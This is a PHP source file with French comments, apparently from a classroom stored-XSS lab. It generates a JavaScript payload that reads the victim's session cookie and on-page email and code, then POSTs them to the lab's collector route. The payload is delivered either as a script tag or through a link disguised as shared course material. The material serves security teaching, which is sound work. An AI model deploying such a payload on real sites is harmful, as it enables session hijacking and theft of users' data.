<?php
declare(strict_types=1);

// Le même exemple est adapté au nom de cookie de chacun des trois modes.
function demo_payload(string $mode, bool $automatic = false): string
{
    $cookie = MODES[$mode]['cookie'];
    $destination = collector_route('/collecte');
    $credentials = hosted_mode() ? 'same-origin' : 'omit';
    $javascript = <<<JS
(() => {
  // Ce code s'exécute DANS le navigateur de la victime.
  const nomCookie = '$cookie';
  const cookie = document.cookie.split('; ')
    .find(element => element.startsWith(nomCookie + '='));
  const session = cookie ? cookie.slice(nomCookie.length + 1) : '';

  // Ces deux informations fictives sont déjà affichées dans la page.
  const email = document.querySelector('[data-demo-email]').textContent.trim();
  const code = document.querySelector('[data-demo-code]').textContent.trim();
  const resultat = document.querySelector('[data-xss-resultat]');
  resultat.textContent = 'Script exécuté · envoi en cours…';

  // Envoi au collecteur du TP. En hébergement, l'authentification de classe reste limitée à cette origine.
  fetch('$destination', {
    method: 'POST',
    mode: 'no-cors',
    credentials: '$credentials',
    body: new URLSearchParams({ mode: '$mode', session, email, code })
  }).then(() => {
  resultat.textContent = 'Script exécuté · requête envoyée au collecteur du TP.';
  }).catch(() => {
    resultat.textContent = 'Script exécuté, mais collecteur du TP inaccessible.';
  });
})();
JS;
    if ($automatic) return "<script>\n" . $javascript . "\n</script>";
    // Dans le scénario principal, le script stocké ne s'exécute qu'au clic sur ce lien.
    return 'Bonjour, voici le support du cours : ' . "\n"
        . '<a href="#document" onclick="' . e($javascript . ' return false;') . '">'
        . 'Consulter le document partagé</a>';
}
